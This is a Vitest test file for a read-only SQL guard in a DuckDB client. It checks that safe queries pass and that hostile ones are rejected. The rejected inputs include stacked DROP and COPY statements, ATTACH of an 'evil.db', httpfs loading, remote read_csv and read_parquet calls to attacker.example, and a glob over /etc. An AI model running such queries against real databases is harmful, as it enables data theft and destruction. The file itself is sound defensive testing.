import { describe, expect, it } from 'vitest';
import { assertReadOnlySql } from './duckdbClient';

describe('duckdbClient read-only SQL guard', () => {
  it('allows safe SELECT, WITH, DESCRIBE, and SUMMARIZE queries', () => {
    expect(assertReadOnlySql('SELECT layer_name, msa_distance FROM layers;')).toBe(
      'SELECT layer_name, msa_distance FROM layers',
    );
    expect(
      assertReadOnlySql('WITH ranked AS (SELECT * FROM layers) SELECT * FROM ranked LIMIT 5'),
    ).toContain('WITH ranked');
    expect(assertReadOnlySql('SUMMARIZE layers')).toBe('SUMMARIZE layers');
  });

  it('blocks multi-statement queries and write/DDL/extension keywords', () => {
    expect(() => assertReadOnlySql('')).toThrow(/empty/i);
    expect(() => assertReadOnlySql('SELECT 1; DROP TABLE layers')).toThrow(/single/i);
    expect(() => assertReadOnlySql('DROP TABLE layers')).toThrow(/read-only/i);
    expect(() => assertReadOnlySql("COPY layers TO '/tmp/x.csv'")).toThrow(/read-only/i);
    expect(() => assertReadOnlySql("SELECT 1 FROM layers WHERE 'a' = 'a' -- ATTACH")).toThrow(
      /blocked/i,
    );
    expect(() => assertReadOnlySql("SELECT 1; COPY layers TO '/tmp/out.csv'")).toThrow(/single/i);
    expect(() => assertReadOnlySql("ATTACH 'evil.db' AS evil")).toThrow(/read-only/i);
    expect(() => assertReadOnlySql('DETACH evil')).toThrow(/read-only/i);
    expect(() => assertReadOnlySql('PRAGMA version')).toThrow(/read-only/i);
    expect(() => assertReadOnlySql('LOAD httpfs')).toThrow(/read-only/i);
    expect(() => assertReadOnlySql('INSTALL httpfs')).toThrow(/read-only/i);
    expect(() => assertReadOnlySql('CALL duckdb_settings()')).toThrow(/read-only/i);
  });

  it('blocks remote URL table functions, httpfs, and external URI schemes', () => {
    expect(() =>
      assertReadOnlySql("SELECT * FROM read_csv('https://attacker.example/leak.csv')"),
    ).toThrow(/blocked/i);
    expect(() =>
      assertReadOnlySql("SELECT * FROM read_parquet('http://attacker.example/p.parquet')"),
    ).toThrow(/blocked/i);
    expect(() =>
      assertReadOnlySql("SELECT * FROM read_json_auto('https://attacker.example/a.json')"),
    ).toThrow(/blocked/i);
    expect(() =>
      assertReadOnlySql("SELECT * FROM 'https://attacker.example/replacement.parquet'"),
    ).toThrow(/blocked/i);
    expect(() => assertReadOnlySql("SELECT * FROM glob('/etc/*')")).toThrow(/blocked/i);
    expect(() => assertReadOnlySql("SELECT * FROM layers WHERE layer_name = 'httpfs'")).toThrow(
      /blocked/i,
    );
  });
});
